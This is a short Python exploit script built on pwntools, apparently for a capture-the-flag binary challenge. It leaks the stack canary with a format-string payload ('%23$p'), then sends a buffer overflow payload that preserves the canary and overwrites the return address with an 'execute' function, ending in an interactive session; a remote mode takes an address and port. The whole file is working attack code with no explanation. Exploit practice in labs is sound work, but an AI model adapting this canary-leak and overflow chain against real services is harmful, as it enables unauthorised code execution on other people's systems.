#!/usr/bin/python3

from pwn import *

def start(argv=[], *a, **kw):
    if args.REMOTE:  # remote -> python3 exp.py 'ADDRESS' 'PORT'
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:  # local
        return process([binary] + argv, *a, **kw)

binary = "(PATH TO BINARY HERE)"

elf = context.binary = ELF(binary,checksec=False)
p = start()
payload = f'%23$p'.encode()
p.sendlineafter(b'', payload)

leak = p.recvuntil(b"rate it", drop=True)

for token in leak.split():
    if token.startswith(b"0x"):
        canary = int(token, 16)
        log.info(f"Canary Value: {hex(canary)}")
        break

syst = elf.sym['execute']

payload = cyclic(64) + p32(canary) + cyclic(12) + p32(syst)

p.sendlineafter(b':', payload)
p.interactive()
